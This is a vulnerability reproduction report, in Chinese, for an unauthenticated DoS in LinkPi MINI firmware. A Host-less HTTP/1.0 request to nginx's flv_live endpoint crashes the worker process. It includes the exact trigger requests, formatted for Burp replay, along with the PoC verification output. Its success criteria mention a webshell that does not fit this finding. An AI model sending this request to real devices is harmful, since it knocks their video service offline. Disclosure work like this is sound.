# VULN-flvlive-null-deref-dos —— LinkPi MINI 20260930 nginx `flv_live` 未认证空指针解引用（HTTP/1.0 无 Host 头 → nginx worker SIGSEGV，80 端口 HTTP 服务崩溃 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi MINI（HiSilicon HI3516CV610，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:2ef676263a0810695bf1abf93047b45ce28a7f54bf4f46be5b46575f6d16c15f`）
- 组件：nginx 1.22.1 + nginx-http-flv-module 1.2.4，`location /flv`（`flv_live on`）
- 根因：
  - nginx-http-flv-module 的 `flv_live` handler 在 **省略 Host 头**（HTTP/1.0）时对 `ngx_str_t` 空指针解引用（对应上游 CVE-2026-65982 报告的缺陷）。
  - `/usr/nginx/conf/web.conf` 默认启用 `location /flv { flv_live on; ... }`，且 rtmp 1935 默认监听。
- 触发：HTTP/1.0（无 Host）`GET /flv?port=1935&app=live`；worker 立即 SIGSEGV、连接无响应即断。
- 可观察现象（实测）：
  - 对照：带 Host 头、或 RTMP 端口未知/缺 app 参数时请求正常返回 500 且 worker 存活。
  - 触发：连接 0 字节即关闭（elapsed 0.00s）；预置的另一个 `flv_live` 长连接被同时切断（keeper recv=eof）。
  - master 约 1 秒内重启 worker（`/dashboard.php` 恢复 302）；重复触发再次切断新 keeper。
- 证据：`evidence/VULN-flvlive-null-deref-dos.pcap`（98 帧，sha256 `27e99be86f54cdf4ae8934acdf81323be06e7f42d39ab66b10ae274acbe33e72`）、`poc/VULN-flvlive-null-deref-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：固件出厂 nginx 配置原样满足（`/usr/nginx/conf/nginx.conf` include rtmp.conf 与 web.conf；`service.json` nginx=true）。镜像 `entry.sh` 已按 `service.sh` 启动 nginx，无需额外容器内操作。
- 攻击者只需访问 80 端口，无需认证/会话/任何 header（恰恰是省略 Host 头）。
- 边界（影响定级）：nginx worker 由 master 自动拉起（实测约 1 s 内恢复）。单次请求造成单 worker 崩溃 + 该 worker 上所有在飞连接被切断（`worker_processes 1`），持续发请求可维持反复崩溃；这是 DoS 非 RCE，崩溃点是对 `ngx_str_t` 的空指针读，未发现内存破坏/信息泄露。
- 触发细节：必须带 `port=<已配置 rtmp 监听端口>`（=1935）与 `app=` 参数；否则 handler 先返回 500。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-mini-20260930.zip`（61,584,443 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3516CV610/rootfs/rootfs-mini-20260930.zip`，
  Last-Modified 2026-10-10）
  - zip sha256：`9a2dbeab3fc7876ae4b152a8e6fbae49ade0c923e8c6f44f0eb218fe08580c05`
  - `rootfs.ubifs`（UBI 镜像，73,793,536 字节，卷号 119611130）sha256：`a1303a4506966d68ee98caaa8a2b6d244b097830b2828f7ff33d0a838adb6d9b`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.ubifs`（ubi_reader 0.8.16，Python venv）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位（dirs=286, files=1717, exec=794, links=1557；
    ubireader 在非 root 下提取为 0644）；`var/run/crond.reboot` 原 inode 000，chmod 644 供 docker build 读取。
  - Web 文件核对：`/link/webflex` 与 ENC1 / ENC1V3 20260930 逐字节一致（`diff -rq` 仅 ENC1V3 多一个 `mixer/` 目录）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/link/shell` 与 ENC1V3 一致，仅 `init/chip.sh`（HI3516CV610 初始化）、新增 `uvc.sh` 及厂商残留的 `.swp` 文件不同。
    `/usr/nginx/conf` 与 ENC1V3 逐字节一致。
- **镜像**：`linkpi-mini:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:2ef676263a0810695bf1abf93047b45ce28a7f54bf4f46be5b46575f6d16c15f`
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（musl，`/lib/ld-musl-arm.so.1`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（静态链接，不需要 LD_LIBRARY_PATH）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（stat XML 内 `<nginx_http_flv_version>1.2.4</...>`），
    `X-Powered-By: PHP/7.3.29`（比 ENC1V3 的 PHP 8.0.28 更旧），php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 / ENC1V3 的差异**（迁移对照用）：
  1. 芯片 HI3516CV610（ENC1 为 HI3520DV400，ENC1V3 为 SS524V100）；rootfs 为 UBIFS；
  2. `/link/webflex`（全部 PHP）与 ENC1 / ENC1V3 字节一致 → Web 层条目的根因原样存在；
  3. **BusyBox v1.34.1**（ENC1 1.20.2；ENC1V3 1.31.1），`tar` 拒绝 symlink 成员；
  4. **PHP 7.3.29**（ENC1 / ENC1V3 为 8.0.28）且构建**缺 `uniqid()`**——`lph_login` 端点 fatal（500）；
  5. **没有 `/link/bin/Monitor`**（app.sh 的 `mk_mon_monitor` 在 HI3516CV610 上也返回空）→ `/RPC6`(7020) 无后端；
  6. `/etc/group` 里 gid 0 同时被命名为 `audio`（`audio:x:0:audio` 排在 root 之后），BusyBox `id` 显示
     `gid=0(audio) groups=0(audio)`（不是 gid 变了，是名字查找取到了 audio）；
  7. `service.json`：ndi/sls/frp/trans=false（ENC1V3 的 ndi/sls/frp 为 true）；无 PTZ/IT6630/Scriptor/mqtt/sls/gdb；
     新增 `uvc.sh`、`misc/capture.json`、`trans.json`。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_mini_20260930 linkpi-mini:20260930
PORT=$(docker port linkpi_mini_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-flvlive-null-deref-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-flvlive-null-deref-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /dashboard.php` | 302 |  |
| 29 | `GET /flv?port=1936&app=live&stream=ctl` | 500 | 177 |
| 41 | `GET /flv?port=1935&app=live&stream=hold_e60ef8f2` | 无响应（超时/挂起） |  |
| 49 | `GET /flv?port=1935&app=live&stream=keep_e60ef8f2` | 无响应（超时/挂起） |  |
| 57 | `GET /flv?port=1935&app=live&stream=trig_e60ef8f2` | 无响应（超时/挂起） |  |
| 71 | `GET /dashboard.php` | 302 |  |
| 83 | `GET /flv?port=1935&app=live&stream=keep_b877c119` | 无响应（超时/挂起） |  |
| 89 | `GET /flv?port=1935&app=live&stream=trig_b877c119` | 无响应（超时/挂起） |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：HTTP/1.0（不带 Host）请求 `/dashboard.php` → 302（无 Host 本身不触发崩溃）

```http
GET /dashboard.php HTTP/1.0
X-Repro-Nonce: RV-b59646cbe6008071a6319ebe
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=dbcadf39b7c6cad5234c1e30eee3d8dd; path=/
Location: /login.php
```

### 第 2 步：对照：`/flv?port=1936`（未监听的 rtmp 端口）→ 500，worker 存活

```http
GET /flv?port=1936&app=live&stream=ctl HTTP/1.0
X-Repro-Nonce: RV-b59646cbe6008071a6319ebe
```

**关键响应**：

```http
HTTP/1.1 500 Internal Server Error
Content-Type: text/html

<html>
<head><title>500 Internal Server Error</title></head>
<body>
<center><h1>500 Internal Server Error</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：HTTP/1.0（不带 Host）请求 `/flv?port=1935&app=live&stream=trig_<tag>` → 连接被挂起/断开（worker 段错误）

```http
GET /flv?port=1935&app=live&stream=trig_e60ef8f2 HTTP/1.0
X-Repro-Nonce: RV-b59646cbe6008071a6319ebe
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：HTTP/1.0 不带 Host 是触发条件之一（PoC 的对照步说明带 Host 的 HTTP/1.1 请求不触发）；该请求没有 HTTP 响应，nginx worker 进程随即因 NULL 解引用退出，nginx master 重新拉起 worker。

### 第 4 步：验证：触发后 `GET /dashboard.php` → 仍 302（master 已重启 worker，服务恢复）

```http
GET /dashboard.php HTTP/1.1
Host: 192.168.1.20
Connection: close
X-Repro-Nonce: RV-b59646cbe6008071a6319ebe
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=4cc2209dc01610ca3c71919fcb487f7c; path=/
Location: /login.php
```

注：PoC 在触发前打开一条 keep-alive 连接（hold），触发后该连接被断开；此处只列关键的三步。

## 5. 判定依据（证据）

- `evidence/VULN-flvlive-null-deref-dos.pcap`：**98 帧**；sha256 `27e99be86f54cdf4ae8934acdf81323be06e7f42d39ab66b10ae274acbe33e72`
- nonce：`RV-b59646cbe6008071a6319ebe`（MANIFEST 同名；PCAP 原始字节出现 **9** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57129`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: HTTP/1.0 (no Host) GET /dashboard.php -> 302 /login.php: resp[:80]=b'HTTP/1.1 302 Found\r\nServer: nginx/1.22.1\r\nDate: Sun, 20 Dec 2026 01:28:28 GMT\r\nC'` |
| PASS | `control: HTTP/1.1 with Host GET /dashboard.php -> 302 /login.php: resp[:80]=b'HTTP/1.1 302 Found\r\nServer: nginx/1.22.1\r\nDate: Sun, 20 Dec 2026 01:28:28 GMT\r\nC'` |
| PASS | `control: no-Host /flv with unknown rtmp port (1936) -> HTTP 500, worker alive: resp[:80]=b'HTTP/1.1 500 Internal Server Error\r\nServer: nginx/1.22.1\r\nDate: Sun, 20 Dec 2026' eof=True` |
| PASS | `control: /flv?port=1935&app=live with Host held open >=2s (no crash): state=open` |
| PASS | `keeper: pre-trigger flv_live connection held open: state=open` |
| PASS | `trigger: HTTP/1.0 no-Host /flv?port=1935&app=live -> closed with no HTTP response: bytes=0 eof=True elapsed=0.00s` |
| PASS | `verify: pre-existing held flv_live connection dropped (single worker died): keeper recv=eof` |
| PASS | `control: after trigger GET /dashboard.php -> 302 (master respawned worker): resp[:60]=b'HTTP/1.1 302 Found\r\nServer: nginx/1.22.1\r\nDate: Sun, 20 Dec '` |
| PASS | `repeat: second trigger closes with no response and drops a fresh keeper: keeper_before=open trigger_bytes=0 eof=True keeper_after=eof` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 同模块其他路径（`flv_live` 的其它参数组合）未穷举；上游 CVE-2026-65982 的完整描述未逐项比对。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-flvlive-null-deref-dos.md`
- 上游：CVE-2026-65982（nginx-http-flv-module flv_live 缺陷）。
